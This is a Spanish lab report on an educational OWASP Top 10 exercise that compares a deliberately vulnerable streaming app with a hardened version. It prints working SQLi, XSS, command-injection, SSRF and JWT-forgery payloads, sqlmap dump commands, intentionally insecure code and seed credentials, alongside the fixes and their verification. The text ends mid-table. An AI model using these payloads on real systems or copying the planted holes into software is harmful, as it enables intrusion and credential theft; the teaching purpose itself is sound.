# Informe General — CineVault

> **Laboratorio de ciberseguridad basado en el OWASP Top 10 (2021)**
> Plataforma de streaming tipo Netflix construida en **dos versiones**: `v1-vulnerable` (explotable) y `v2-secure` (mitigada).
> Este informe consolida la arquitectura de despliegue, las vulnerabilidades de la v1, su remediación en la v2 y todas las pruebas (funcionales y de pentest) realizadas sobre ambas versiones.
>
> **Fechas de la campaña**: Jul 31 – Ago 01, 2026 · **Entorno**: Docker Desktop (Windows) · **Objetivo pentest v1**: `http://localhost:3000` · **Objetivo pentest v2**: `https://localhost:8443`

---

## Tabla de contenido

1. [Resumen ejecutivo](#1-resumen-ejecutivo)
2. [Cumplimiento del objetivo](#2-cumplimiento-del-objetivo)
3. [Arquitectura de despliegue general](#3-arquitectura-de-despliegue-general)
4. [Stack tecnológico](#4-stack-tecnológico)
5. [CineVault v1 — versión vulnerable](#5-cinevault-v1--versión-vulnerable)
6. [Vulnerabilidades de la v1 a detalle](#6-vulnerabilidades-de-la-v1-a-detalle)
7. [Cómo se solucionó en la v2](#7-cómo-se-solucionó-en-la-v2)
8. [Campaña de pentest sobre v1](#8-campaña-de-pentest-sobre-v1)
9. [Verificación de seguridad en v2](#9-verificación-de-seguridad-en-v2)
10. [Pruebas funcionales automatizadas (v1 y v2)](#10-pruebas-funcionales-automatizadas-v1-y-v2)
11. [Bases de datos](#11-bases-de-datos)
12. [Guía rápida de despliegue](#12-guía-rápida-de-despliegue)
13. [Conclusión](#13-conclusión)
14. [Referencias y estructura del proyecto](#14-referencias-y-estructura-del-proyecto)

---

## 1. Resumen ejecutivo

CineVault es una aplicación web de streaming (catálogo de películas vía **TMDB API**) construida como laboratorio educativo de ciberseguridad. El proyecto entrega:

| Versión | Ubicación | Característica | Objetivo |
|---------|-----------|----------------|----------|
| **v1** | `cinevault/v1-vulnerable` | **VULNERABLE** — OWASP Top 10 intencional | Ser explotada con herramientas reales (sqlmap, Burp, nmap, nikto, ZAP) |
| **v2** | `cinevault/v2-secure` | **SEGURA** — controles OWASP remediados | Que los mismos ataques **fallen** |

**Resultados clave de la campaña:**

- **v1**: se confirmaron **12 vulnerabilidades** (8 del OWASP Top 10 + 4 hallazgos adicionales), con **evidencia real** de cada una: SQLi con **dump de credenciales** vía sqlmap, Stored XSS ejecutándose, IDOR leyendo el perfil del admin, RCE con `whoami`, SSRF hacia servicios internos, forja de JWT con acceso al panel admin.
- **v2**: los mismos ataques **fueron bloqueados** — sqlmap reporta *"not injectable"*, IDOR responde `403`, SSRF `400`, JWT forjado `403`, y el rate-limit responde `429` tras 10 intentos.
- **Despliegue**: v2 se sirve a través de **Nginx como reverse proxy con HTTPS** (certificado SSL/TLS autofirmado generado con OpenSSL, `CN=localhost`).

> ⚠️ **Aviso legal**: proyecto **exclusivamente educativo**. Ejecutar solo en un laboratorio aislado. No usar en producción ni contra sistemas que no te pertenezcan.

---

## 2. Cumplimiento del objetivo

Requisitos del enunciado (`objetivo.txt`) y dónde se cumplen:

| # | Requisito del objetivo | Estado | Dónde se evidencia |
|---|------------------------|--------|--------------------|
| 1 | Aplicación **vulnerable v1** basada en OWASP Top 10 (RCE, SQLi, etc.) | ✅ | `cinevault/v1-vulnerable/server.js`, §6 de este informe |
| 2 | **Sanitizar todo** en una versión 2 | ✅ | `cinevault/v2-secure/server.js`, §7 de este informe |
| 3 | **Arquitectura de despliegue** con las tecnologías usadas | ✅ | `docs/arquitectura-despliegue.md`, §3 de este informe |
| 4 | **Guía** de cómo levantar la app en entorno local (VM, Docker, GNS3…) con escenario realista | ✅ | `docs/guia-laboratorio-docker.md`, §12 de este informe |
| 5 | v2 levantada con **certificado SSL/TLS** (openssl o free) para **HTTPS** | ✅ | `nginx/nginx.conf` + `nginx/certs/` (OpenSSL autofirmado), §3.4 |
| 6 | **SQLi automatizado con sqlmap** descubriendo credenciales de acceso | ✅ | §8.3: dump de la tabla `usuarios` (3 de 4 hashes MD5 descifrados) |
| 7 | Documentación adecuada + **guía de pruebas de penetración** | ✅ | `guia-penetracion-v1.md` y `guia-penetracion-v2.md` |
| 8 | Adjuntar **todo el código y las bases de datos** de ambas versiones | ✅ | `cinevault/v1-vulnerable/`, `cinevault/v2-secure/`, `database/cinevault_v1.sql`, `database/cinevault_v2.sql` |

---

## 3. Arquitectura de despliegue general

### 3.1 Topología del laboratorio

```
                    LABORATORIO LOCAL (Docker Desktop)
┌────────────────────────────────────────────────────────────────────────────────────┐
│                                                                                    │
│  ATACANTE (Kali / host)                    RED INTERNA DOCKER (bridge)             │
│  ┌───────────────┐                    ┌────────────────────────────────────────┐  │
│  │ sqlmap        │                    │                                        │  │
│  │ nmap / nikto  │  HTTP :3000        │   ┌─────────────────────────────┐      │  │
│  │ Burp / ZAP    │ ────────────────►  │   │          app-v1             │      │  │
│  │ navegador     │  HTTPS :8443       │   │  Node 22 + Express (v1)     │      │  │
│  └───────┬───────┘                    │   │  :3000                      │      │  │
│          │  ▲                         │   └───────────┬─────────────────┘      │  │
│          │  │                         │               │ TCP 3306               │  │
│          ▼  │                         │               ▼                        │  │
│   HOST (Windows)                      │   ┌─────────────────────────────┐      │  │
│   :3000 (v1) :8443/:8080 (v2 TLS)     │   │            db               │      │  │
│   :3001 (v2 directa)                  │   │  MySQL 8 — cinevault (MD5)  │      │  │
│                                        │   └─────────────────────────────┘      │  │
│                                        │                                        │  │
│                                        │   ┌─────────────────────────────┐      │  │
│    HTTPS :8443  ─────────────────────►  │   │         nginx-v2           │      │  │
│    HTTP  :8080 (→301 HTTPS)             │   │  reverse proxy + TLS 1.2/1.3│      │  │
│                                        │   └───────────┬─────────────────┘      │  │
│                                        │               │ proxy_pass            │  │
│                                        │               ▼                        │  │
│                                        │   ┌─────────────────────────────┐      │  │
│                                        │   │          app-v2             │      │  │
│                                        │   │  Node 22 + Express (segura) │      │  │
│                                        │   │  :3001                      │      │  │
│                                        │   └───────────┬─────────────────┘      │  │
│                                        │               │ TCP 3307               │  │
│                                        │               ▼                        │  │
│                                        │   ┌─────────────────────────────┐      │  │
│                                        │   │           db-v2             │      │  │
│                                        │   │  MySQL 8 — cinevault_secure  │      │  │
│                                        │   │  (bcrypt)                   │      │  │
│                                        │   └─────────────────────────────┘      │  │
│                                        └────────────────────────────────────────┘  │
└────────────────────────────────────────────────────────────────────────────────────┘
```

### 3.2 Componentes y puertos

| Servicio | Imagen / Build | Contenedor | Puerto interno | Puerto publicado | Rol |
|----------|----------------|------------|----------------|------------------|-----|
| `db` | `mysql:8` | `cinevault-mysql` | 3306 | **3306** | BD vulnerable `cinevault` (MD5) |
| `app-v1` | `cinevault/v1-vulnerable/Dockerfile` | `cinevault-v1` | 3000 | **3000** | App vulnerable (OWASP Top 10) |
| `db-v2` | `mysql:8` | `cinevault-mysql-v2` | 3306 | **3307** | BD segura `cinevault_secure` (bcrypt) |
| `app-v2` | `cinevault/v2-secure/Dockerfile` (con ffmpeg) | `cinevault-v2` | 3001 | **3001** | App segura (mitigaciones OWASP) |
| `nginx-v2` | `nginx:alpine` | `cinevault-nginx-v2` | 80/443 | **8080 / 8443** | Reverse proxy HTTPS, HSTS, CSP |

### 3.3 Flujo de petición

- **v1**: Navegador/tool → `HTTP :3000` → `app-v1` → queries **concatenadas** → `db` (MySQL `:3306`).
- **v2**: Navegador → `HTTPS :8443` → `nginx-v2` (termina TLS, añade cabeceras HSTS/CSP) → `proxy_pass` → `app-v2` `:3001` → **prepared statements** → `db-v2` `:3307`.
  - `HTTP :8080` responde `301` redirigiendo a HTTPS.
  - `:3001` es la app directa (comunicación interna / pruebas).

### 3.4 TLS / HTTPS

- Certificado SSL/TLS **autofirmado** generado con **OpenSSL**: `nginx/certs/cert.crt` + `cert.key`.
- `subject=CN=localhost`, `issuer=CN=localhost`, **vigencia 1 año** (01/08/2026 → 01/08/2027), y la clave privada **coincide** con el certificado (verificado con `openssl`).
- Configuración Nginx (`nginx/nginx.conf`): `ssl_protocols TLSv1.2 TLSv1.3`, `ssl_ciphers HIGH:!aNULL:!MD5`, `server_tokens off`, HSTS `max-age=31536000; includeSubDomains`, `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`, CSP.
- **Verificación real** (Ago 01, 2026): `openssl s_client` → `TLSv1.3`, cipher `TLS_AES_256_GCM_SHA384`, `subject=CN=localhost`; `curl -k https://localhost:8443/health` → `200 {"status":"ok",...}`.

---

## 4. Stack tecnológico

| Capa | Tecnología | v1 | v2 |
|------|-----------|----|----|
| Backend | Node.js 22 + Express 4 | ✅ | ✅ |
| Frontend | EJS (Server-Side Rendering) | ✅ (escape `<%- %>`) | ✅ (escape `<%= %>`) |
| Base de datos | MySQL 8 | `cinevault` (MD5) | `cinevault_secure` (bcrypt) |
| Contenerización | Docker / Docker Compose | ✅ | ✅ |
| Reverse proxy | Nginx | — | ✅ (HTTPS, HSTS, CSP) |
| TLS | OpenSSL (cert autofirmado) | — | ✅ |
| Seguridad en código | — | — | `bcryptjs`, `helmet`, `express-rate-limit`, `express-validator`, `execFile()`, prepared statements, anti-SSRF |
| Pentesting | Kali, sqlmap, Burp, nmap, nikto, ZAP, pwsh | ✅ | ✅ (verificación) |

---

## 5. CineVault v1 — versión vulnerable

Funcionalidades: registro/login, catálogo TMDB, búsqueda y detalle, favoritos, comentarios y reportes, panel de administración (usuarios, comentarios, reportes).

Base de datos `database/cinevault_v1.sql` — usuarios seed con **hashes MD5 sin salt**:

| id | email | rol | hash MD5 | password en claro |
|----|-------|-----|----------|-------------------|
| 1 | admin@cinevault.com | admin | `21232f297a57a5a743894a0e4a801fc3` | `admin` |
| 2 | usuario1@cinevault.com | user | `25280d36524a8df9d679d549677579726` | *(no descifrado)* |
| 3 | usuario2@cinevault.com | user | `5f4dcc3b5aa765d61d8327deb882cf99` | `password` |
| 4 | test@cinevault.com | user | `098f6bcd4621d373cade4e832627b4f6` | `test` |

> El seed de v1 incluye un comentario con `<script>alert("XSS vulnerable")</script>` ya almacenado (tabla `comentarios`).

---

## 6. Vulnerabilidades de la v1 a detalle

### 6.1 Resumen ejecutivo

**Hallazgos principales (OWASP Top 10):**

| # | Vulnerabilidad | OWASP | Severidad | Ubicación |
|---|----------------|-------|-----------|-----------|
| 1 | SQL Injection | A03 | **Crítica** | `server.js:165` (login) + 9 endpoints más |
| 2 | Stored XSS | A03 | **Alta** | `views/movie-detail.ejs:113`, `server.js:336` |
| 3 | Broken Access Control (IDOR) | A01 | **Alta** | `server.js:250-291` (`GET /perfil/:id`) |
| 4 | Authentication Failure | A07 | **Alta** | `server.js:43-52`, `server.js:191-194` |
| 5 | Cryptographic Failure (MD5) | A02 | **Alta** | `server.js:65-67`, `server.js:223-224` |
| 6 | RCE / Command Injection | A03 | **Crítica** | `server.js:452` (`POST /thumbnail`) |
| 7 | SSRF | A10 | **Alta** | `server.js:415-436` (`POST /import-image`) |
| 8 | Security Misconfiguration | A05 | **Media** | `server.js:171,229,264,279,506,631,642-645` |

**Hallazgos adicionales confirmados:**

| # | Vulnerabilidad | OWASP | Severidad | Ubicación |
|---|----------------|-------|-----------|-----------|
| 9 | JWT forjable (secret débil) → escalada a admin | A07/A01 | **Crítica** | `server.js:81, 186` |
| 10 | CSRF (sin tokens, `sameSite:false`) | A01 | **Media** | `server.js:48-51` |
| 11 | Escritura de archivos arbitraria | A03 | **Alta** | `server.js:426-429` |
| 12 | Divulgación de información / secrets | A05 | **Media** | `.env`, `server.js:21` |

### 6.2 SQL Injection — A03 (Crítica)

La entrada del usuario se concatena en la consulta SQL. **10 endpoints inyectables**:

| Endpoint | Consulta vulnerable |
|----------|---------------------|
| `POST /login` | `SELECT * FROM usuarios WHERE email='${email}' AND password=MD5('${password}')` |
| `POST /registro` | `INSERT INTO usuarios ... VALUES ('${email}', '${passwordHash}', '${nombre}', 'user')` |
| `GET /perfil/:id` | `... WHERE id = ${userId}` y `... WHERE f.usuario_id = ${userId}` |
| `GET /pelicula/:id` | `... WHERE c.pelicula_id_tmdb = ${movieId}` |
| `POST /pelicula/:id/comentario` | `INSERT INTO comentarios ... VALUES (${currentUser.id}, ${movieId}, '${texto}')` |
| `POST /comentario/:id/reportar` | `INSERT INTO reportes ... VALUES (${commentId}, ${currentUser.id}, '${motivo}')` |
| `POST /pelicula/:id/favorito` | `SELECT/DELETE/INSERT ... ${currentUser.id} ... ${movieId}` |
| `POST /admin/users/:id/block` | `UPDATE usuarios SET bloqueado = TRUE WHERE id = ${req.params.id}` |
| `POST /admin/comments/:id/delete` | `DELETE FROM comentarios WHERE id = ${req.params.id}` |
| `POST /admin/reports/:id/resolve` | `UPDATE reportes SET estado = 'resuelto' WHERE id = ${req.params.id}` |

**Payload (bypass de autenticación):**
```
POST /login
email=' OR '1'='1'-- -&password=x
```

**Resultado real:** `302 → /perfil/1` con token firmado `rol:"admin"` (escalada a admin sin credenciales). Con **sqlmap** se detectó la inyección con dos técnicas (**boolean-based blind** + **error-based `EXTRACTVALUE`**), se enumeraron 5 bases de datos y se hizo **dump de `usuarios`** (ver §8.3).

### 6.3 Stored XSS — A03 (Alta)

El comentario se almacena sin sanitizar y se renderiza **sin escapar**:
```html
<!-- views/movie-detail.ejs:113 -->
<p><%- comment.texto %></p>
```
**Payload:** `<script>alert(document.cookie)</script>`

**Resultado real:** se almacenó crudo en BD (comentario id 78/82) y en `/pelicula/550` se confirmó el renderizado `<p><script>alert(document.cookie)</script></p>` → se ejecuta en el navegador de la víctima. Combinado con la cookie `httpOnly:false` permite robar la sesión.

### 6.4 Broken Access Control / IDOR — A01 (Alta)

`GET /perfil/:id` valida solo que exista sesión, no que el perfil pertenezca al usuario:
```js
app.get('/perfil/:id', (req, res) => {
  const currentUser = getCurrentUser(req);
  if (!currentUser) return res.redirect('/login');
  // VULN: no se valida propiedad ni rol
  const query = `SELECT ... FROM usuarios WHERE id = ${userId}`;
```
**Resultado real:** login como `usuario2@cinevault.com` y `GET /perfil/1` devolvió **HTTP 200** exponiendo `admin@cinevault.com`.

### 6.5 Authentication Failure — A07 (Alta)

- Sesión con secret por defecto (`cinevault-secret-key`), `httpOnly:false`, `sameSite:false`, `saveUninitialized:true`.
- JWT cookie sin `HttpOnly`, `Secure`, `SameSite`.
- Sin rate-limit ni bloqueo de cuentas → fuerza bruta.

**Resultado real (nmap/nikto):** cookie `connect.sid` **sin** `HttpOnly`, `SameSite`, `Secure`; cabecera `X-Powered-By: Express`.

### 6.6 Cryptographic Failure — A02 (Alta)

```js
function generateMD5Hash(password) {
  return crypto.createHash('md5').update(password).digest('hex');
}
```
**Resultado real:** sqlmap descifró **3 de 4 hashes** MD5 (sin salt) de la tabla `usuarios` (`admin`, `password`, `test`). Con `admin/admin` se accede directamente al panel de administración.

### 6.7 RCE / Command Injection — A03 (Crítica)

```js
const cmd = 'ffmpeg -i "' + archivo + '" -frames:v 1 thumb.jpg';
exec(cmd, (error, stdout, stderr) => { ... });
```
**Payload:** `POST /thumbnail` con `archivo=x.mp4" & whoami & echo "`

**Resultado real:** el servidor devolvió en `stdout`: `terry-rex\microsoft` → **ejecución remota de comandos confirmada** (funciona aunque `ffmpeg` no esté instalado). Además se exponen `cmd`, `stdout` y `stderr`.

### 6.8 SSRF — A10 (Alta)

`POST /import-image` descarga cualquier URL sin validar y escribe el resultado en `public/uploads/`:
```js
const response = await axios.get(url, { responseType: 'arraybuffer' });
fs.writeFileSync(uploadPath, response.data);
```
**Payload:** `POST /import-image` con `url=http://127.0.0.1:3000/health`

**Resultado real:** `{"success":true,"filename":"b1891361c5999c6a.img","contentLength":54}` — el archivo guardado contiene la respuesta interna `{"status":"ok","timestamp":"..."}` → acceso a servicios internos/red local.

### 6.9 Security Misconfiguration — A05 (Media)

- Stack traces expuestos al cliente: middleware global envía `err.stack` (`server.js:642-645`).
- Cabeceras inseguras, sin Helmet, sin HTTPS.
- `/health` filtra detalles del motor de BD.

**Resultado real (nikto):** cookie sin `secure`/`httponly`, falta `X-Frame-Options`, falta `X-Content-Type-Options`, `/login/` expuesto, leak de inodes vía ETag. (nmap): `X-Powered-By: Express`.

### 6.10 Hallazgos adicionales

- **JWT forjable (Crítica):** el token se firma con `cinevault-jwt-secret-key`. Un atacante firma su propio token `rol:"admin"` → `GET /admin/dashboard` devolvió **HTTP 200** sin login.
- **CSRF (Media):** `sameSite:false` y sin tokens → un sitio malicioso puede forzar POSTs (comentarios, favoritos, bloqueos, borrados).
- **Escritura arbitraria de archivos (Alta):** `/import-image` escribe cualquier contenido en `public/uploads/` sin validar tipo ni tamaño.
- **Divulgación de información (Media):** `.env` versionado con credenciales, TMDB API key hardcodeada.

### 6.11 Cadena de explotación completa (kill chain)

```
nmap (descubrimiento) → nikto (misconfig) → sqlmap (SQLi, dump credenciales)
→ crack MD5 / login SQLi → IDOR (perfil de admin) → forjar JWT admin
→ panel admin → Stored XSS (robo de sesión) → SSRF (servicios internos)
→ RCE (command injection) → control total del servidor
```

---

## 7. Cómo se solucionó en la v2

### 7.1 Matriz comparativa

| # | Vulnerabilidad v1 | OWASP | Estado v1 | Remediación en v2 | Estado v2 |
|---|-------------------|-------|-----------|-------------------|-----------|
| 1 | SQL Injection | A03 | Vulnerable | **Prepared Statements** (`pool.query(sql, [params])`) en los 10 endpoints | **MITIGADO** |
| 2 | Stored XSS | A03 | Vulnerable | Escape EJS `<%= %>` + sanitización backend (`sanitizeInput`/`express-validator`) | **MITIGADO** |
| 3 | IDOR | A01 | Vulnerable | Validación de **ownership** (`currentUser.id === targetUserId`) + RBAC → `403` | **MITIGADO** |
| 4 | Authentication Failure | A07 | Vulnerable | Cookies `HttpOnly`, `SameSite:strict`, `Secure` + **rate-limit** (10 req/15m) + bloqueo tras intentos | **MITIGADO** |
| 5 | Cryptographic Failure (MD5) | A02 | Vulnerable | **bcrypt** con salt (cost factor 10) | **MITIGADO** |
| 6 | RCE / Command Injection | A03 | Vulnerable | **`execFile('ffmpeg', [...])`** sin shell process | **MITIGADO** |
| 7 | SSRF | A10 | Vulnerable | `validateSSRFUrl()`: bloqueo `localhost`, IPs privadas RFC 1918, metadatos, esquemas no HTTP | **MITIGADO** |
| 8 | Security Misconfiguration | A05 | Vulnerable | **Helmet** (CSP, HSTS, nosniff), errores 500 genéricos, HTTPS vía Nginx | **MITIGADO** |
| 9 | JWT forjable | A07/A01 | Vulnerable | **`JWT_SECRET` robusto** desde `.env` + firma estricta | **MITIGADO** |
| 10 | CSRF | A01 | Vulnerable | `sameSite:'strict'` | **MITIGADO** |
| 11 | Escritura arbitraria | A03 | Vulnerable | Nombres aleatorios (`crypto.randomBytes`), validación de extensión y anti path-traversal | **MITIGADO** |
| 12 | Divulgación de secrets | A05 | Vulnerable | `.env` fuera del repo, sin claves hardcodeadas | **MITIGADO** |

### 7.2 Detalle técnico (código vulnerable → seguro)

**SQL Injection → Prepared Statements**
```js
// v1 (vulnerable)
const query = `SELECT * FROM usuarios WHERE email='${email}' AND password=MD5('${password}')`;
// v2 (seguro)
const query = 'SELECT * FROM usuarios WHERE email = ?';
pool.query(query, [email], ...);
```
Los parámetros se tratan como literales: `'`, `--`, `UNION`, `OR '1'='1'` pierden efecto.

**Stored XSS → Escape + sanitización**
```js
// v1: <p><%- comment.texto %></p>
// v2 backend
const sanitizedText = sanitizeInput(req.body.texto); // & < > " ' / → entidades
```
```html
<!-- v2 frontend: escape automático -->
<p><%= comment.texto %></p>
```

**IDOR → RBAC + ownership**
```js
if (currentUser.id !== targetUserId && !isAdmin(currentUser)) {
  return res.status(403).send('Acceso no autorizado');
}
```

**MD5 → bcrypt**
```js
// v1: crypto.createHash('md5').update(password).digest('hex');
// v2
const passwordHash = bcrypt.hashSync(password, 10);   // salt + cost 10
const isValid = bcrypt.compareSync(password, user.password);
```

**RCE → execFile() sin shell**
```js
// v1: exec('ffmpeg -i "' + archivo + '" ...')  → shell, inyectable
// v2
const safeFilename = path.basename(archivo);           // anti path-traversal
execFile('ffmpeg', ['-i', inputPath, '-frames:v', '1', '-y', outputPath], { timeout: 5000 }, cb);
```
`execFile()` ejecuta el binario directamente; `;`, `|`, `&&`, `` ` `` no se interpretan.

**SSRF → validateSSRFUrl()**
```js
if (!validateSSRFUrl(url)) {
  return res.status(400).json({ error: 'URL no permitida por políticas de seguridad (SSRF bloqueado)' });
}
```
Bloquea `localhost`, `127.0.0.1`, `0.0.0.0`, `::1`, `10.x`, `192.168.x`, `169.254.x`, `172.16–31.x`, dominios `.internal`/`.local`, y esquemas no HTTP(S). Además el fetch limita `timeout: 3000` y `maxContentLength: 5MB`.

**Security Misconfiguration → Helmet + errores genéricos**
```js
app.use(helmet({ contentSecurityPolicy: { directives: { defaultSrc: ["'self'"], ... } }, crossOriginEmbedderPolicy: false }));
// Middleware de error sin stack trace:
app.use((err, req, res, next) => {
  res.status(500).send('<h1>Error interno del servidor</h1>...');  // sin err.stack
});
```

**JWT forjable → secret robusto**
```js
const JWT_SECRET = process.env.JWT_SECRET || 'cinevault-secure-jwt-secret-key-production-change-2026';
// Token firmado con expiración de 24h; el secret de v1 ya no es aceptado.
```

**CSRF → cookies seguras**
```js
cookie: { httpOnly: true, maxAge: 24*60*60*1000, sameSite: 'strict', secure: process.env.NODE_ENV === 'production' }
```

**Escritura arbitraria → nombres aleatorios**
```js
const filename = crypto.randomBytes(8).toString('hex') + '.img';  // no adivinable
```

**Secrets → variables de entorno** (`docker-compose.yml` inyecta `SESSION_SECRET`, `JWT_SECRET`, `DB_PASSWORD`…; `.env` no versionado).

### 7.3 Controles adicionales de v2

- **Auditoría**: tabla `logs_seguridad` (login exitoso, registro, reportes, bloqueos) visible en `/admin/dashboard`.
- **Rate limiting** en toda la API (general 500 req/15m) y específico en `/login` y `/registro` (10 req/15m).
- **Health check con BD**: `/health` valida `SELECT 1` y responde `503 DB_UNAVAILABLE` si la BD falla.
- **Nginx + HTTPS**: cabeceras HSTS/CSP/X-Frame-Options/nosniff, `server_tokens off`, TLS 1.2/1.3.

---

## 8. Campaña de pentest sobre v1

> Alcance: `http://localhost:3000`, MySQL 8.4.11 (`:3306`), black-box + white-box. Herramientas: nmap 7.80, nikto 2.1.6 (Docker), sqlmap 1.10.7, curl, node, pwsh. Scripts reproducibles en `cinevault/tests/pentest-v1/`.

### 8.1 Fase 1 — Reconocimiento

**nmap** `nmap -sV -p 3000,3306 127.0.0.1`:

| Puerto | Servicio |
|--------|----------|
| 3000/tcp | Node.js (Express) |
| 3306/tcp | MySQL 8.4.11 |

Hallazgos: `X-Powered-By: Express`, cookie `connect.sid` sin flags, métodos `GET HEAD POST OPTIONS`.

**nikto** (vía Docker): cookie sin `secure`/`httponly`, falta `X-Frame-Options` y `X-Content-Type-Options`, `/login/` expuesto, leak de ETag.

### 8.2 Fase 2 — Explotación manual

| Ataque | Payload | Resultado real |
|--------|---------|----------------|
| SQLi bypass login | `email=' OR '1'='1'-- -` | `302 → /perfil/1` con token `rol:"admin"` |
| Stored XSS | `<script>alert(document.cookie)</script>` | Almacenado crudo y renderizado en `/pelicula/550` |
| IDOR | `GET /perfil/1` como usuario2 | `HTTP 200` → `admin@cinevault.com` |
| SSRF | `url=http://127.0.0.1:3000/health` | Archivo `.img` con respuesta interna guardado en `public/uploads/` |
| RCE | `archivo=x.mp4" & whoami & echo "` | `whoami` → `terry-rex\microsoft` en `stdout` |

### 8.3 Fase 3 — SQLi automatizado con sqlmap (descubrimiento de credenciales)

```bash
sqlmap -r tests/pentest-v1/login-request.txt -p email --technique=BE --batch
sqlmap -r tests/pentest-v1/login-request.txt -p email --technique=BE -D cinevault -T usuarios --dump --batch
```

- **Detección**: boolean-based blind + error-based `EXTRACTVALUE` (MySQL ≥ 5.1).
- **BD enumeradas**: `cinevault`, `information_schema`, `mysql`, `performance_schema`, `sys`.
- **Dump de credenciales** (CSV en `evidencias/sqlmap-out/`):

| email | password descifrada | rol |
|-------|---------------------|-----|
| admin@cinevault.com | `admin` | admin |
| usuario2@cinevault.com | `password` | user |
| test@cinevault.com | `test` | user |
| usuario1@cinevault.com | *(hash no descifrado)* | user |

Con `admin/admin` se inicia sesión directa al panel de administración.

### 8.4 Fase 4 — Forja de JWT

```bash
node -e "console.log(require('jsonwebtoken').sign({id:1,email:'admin@cinevault.com',rol:'admin'},'cinevault-jwt-secret-key',{expiresIn:'24h'}))"
curl -s -i -b "token=<TOKEN>" http://localhost:3000/admin/dashboard
```
**Resultado:** `HTTP 200` — acceso al panel admin sin login (evidencia `05-forja-jwt.txt`).

### 8.5 Evidencias del pentest v1

| Evidencia | Contenido |
|-----------|-----------|
| `evidencias/01-nmap.txt` | Puertos, cabeceras, métodos HTTP |
| `evidencias/02-nikto.txt` | Hallazgos de Nikto |
| `evidencias/03-explotacion-manual.txt` | Respuestas reales de los 5 ataques |
| `evidencias/03-xss-render.txt` | Confirmación del renderizado XSS |
| `evidencias/04-sqlmap.txt` | Salida cruda de sqlmap |
| `evidencias/04-sqlmap-resumen.txt` | Resumen: inyección, BDs, credenciales |
| `evidencias/05-forja-jwt.txt` | Token forjado + HTTP 200 en admin |
| `evidencias/sqlmap-out/.../usuarios.csv` | Credenciales extraídas |

Scripts reproducibles: `pentest-v1/01-reconocimiento-nmap.ps1` … `05-forja-jwt.ps1` + `login-request.txt`.

---

## 9. Verificación de seguridad en v2

> Alcance: `https://localhost:8443` (Nginx) / `http://localhost:3001` (app). Scripts en `cinevault/tests/pentest-v2/`. El mismo exploit que en v1 ahora **falla**.

| # | Ataque (el mismo de v1) | Resultado en v2 | Evidencia |
|---|-------------------------|-----------------|-----------|
| 1 | Reconocimiento de cabeceras (nmap/curl) | HSTS, `X-Frame-Options: DENY`, `nosniff`, CSP **presentes**; `X-Powered-By` **eliminado** | `evidencias/01-reconocimiento-v2.txt` |
| 2 | SQLi automatizada (sqlmap sobre `/login`) | `[CRITICAL] all tested parameters appear to be not injectable` | `evidencias/02-sqli-sqlmap-v2.txt` |
| 3 | Stored XSS en comentarios | Se muestra escapado `&lt;script&gt;…&lt;/script&gt;`, **no ejecuta** | `evidencias/03-explotacion-manual-v2.txt` |
| 4 | IDOR (`GET /perfil/1` como user) | **`403 Forbidden`** (control de acceso) | `evidencias/03-explotacion-manual-v2.txt` |
| 5 | SSRF (`url=http://127.0.0.1/health`) | **`400 Bad Request`** ("SSRF bloqueado") | `evidencias/03-explotacion-manual-v2.txt` |
| 6 | RCE (`/thumbnail` con `; whoami`) | `execFile()` sin shell → **no hay inyección** | `evidencias/03-explotacion-manual-v2.txt` |
| 7 | Forja de JWT (secret de v1) | **`403 Forbidden`** (firma inválida) | `evidencias/04-forja-jwt-v2.txt` |
| 8 | Rate-limit (fuerza bruta en `/login`) | Tras 10 intentos → **`429 Too Many Requests`** | — |
| 9 | TLS/HTTPS | `TLSv1.3`, `TLS_AES_256_GCM_SHA384`, `subject=CN=localhost`; `/health` 200 | — |

**Conclusión de la verificación:** los 12 hallazgos de v1 están **completamente neutralizados** en v2 (código + middleware + arquitectura de red).

---

## 10. Pruebas funcionales automatizadas (v1 y v2)

Ambas versiones incluyen una suite con `node --test` (7 archivos + `helpers/`) que levanta el **servidor real** como proceso hijo en un puerto aleatorio (`tests/helpers/server.js`) y hace aserciones contra MySQL (`tests/helpers/db.js`).

**Ejecución (requiere la BD de cada versión corriendo):**
```bash
cd cinevault/v1-vulnerable   # o cinevault/v2-secure
npm test    # node --test --test-concurrency=1 "tests/*.test.js"
```

### 10.1 Suite de v1 (`cinevault/v1-vulnerable/tests/`)

| Suite | Cobertura |
|-------|-----------|
| `test-01-catalogo.test.js` | `/`, `/search`, `/pelicula/550` (TMDB) |
| `test-02-auth.test.js` | `/login`, `/registro`, `/logout` |
| `test-03-perfil.test.js` | Redirección sin sesión, perfil propio |
| `test-04-comentarios.test.js` | Crear/reportar comentarios, 401 sin sesión |
| `test-05-favoritos.test.js` | Agregar/quitar favoritos, 401 sin sesión |
| `test-06-admin.test.js` | 403 para usuarios, dashboard, bloqueo, borrado, resolución |
| `test-07-misc.test.js` | `/health` y página 404 |

> Valida que la app es **funcional** → las vulnerabilidades son **alcanzables** (la explotación se confirma en el pentest).

### 10.2 Suite de v2 (`cinevault/v2-secure/tests/`) — verifica mitigaciones

| Suite | Cobertura |
|-------|-----------|
| `test-01-catalogo.test.js` | `/` carga catálogo; `/search` 200; sin `q` redirige a `/` |
| `test-02-auth.test.js` | Registro crea usuario con **bcrypt**; login válido; login inválido falla |
| `test-03-perfil.test.js` | Perfil propio OK; **IDOR → 403** para no-admin |
| `test-04-comentarios.test.js` | Comentario **sanitizado**; renderizado con **HTML escapado** (`<%= %>`) |
| `test-05-favoritos.test.js` | Alterna favorito correctamente |
| `test-06-admin.test.js` | `/admin/dashboard` **403** para usuario regular; **200** para admin; lista de usuarios |
| `test-07-misc.test.js` | `/health` OK; **SSRF a `127.0.0.1` bloqueado (400/401)** |

---

## 11. Bases de datos

| Aspecto | `database/cinevault_v1.sql` | `database/cinevault_v2.sql` |
|---------|------------------------------|------------------------------|
| Base de datos | `cinevault` | `cinevault_secure` |
| Contraseñas | **MD5 sin salt** (`VARCHAR(64)`) | **bcrypt** (`VARCHAR(255)`, hash `$2b$10$…`) |
| Tablas | `usuarios`, `peliculas`, `favoritos`, `comentarios`, `reportes`, `actividad` | iguales + **`logs_seguridad`** (auditoría) |
| FKs | Favoritos/comentarios **sin** FK a `peliculas` | Favoritos/comentarios **con** FK a `peliculas` |
| Seed usuarios | 4 usuarios (MD5) | 4 usuarios (bcrypt, mismo email/rol) |
| Seed películas | 5 películas (TMDB) | 5 películas (idénticas) |
| Seed comentarios | Incluye **payload XSS** almacenado | Texto **sanitizado** (sin payload) |

---

## 12. Guía rápida de despliegue

```bash
# Desde la raíz del proyecto: levantar el laboratorio completo
docker compose up --build -d
docker compose ps
```

| Acceso | URL |
|--------|-----|
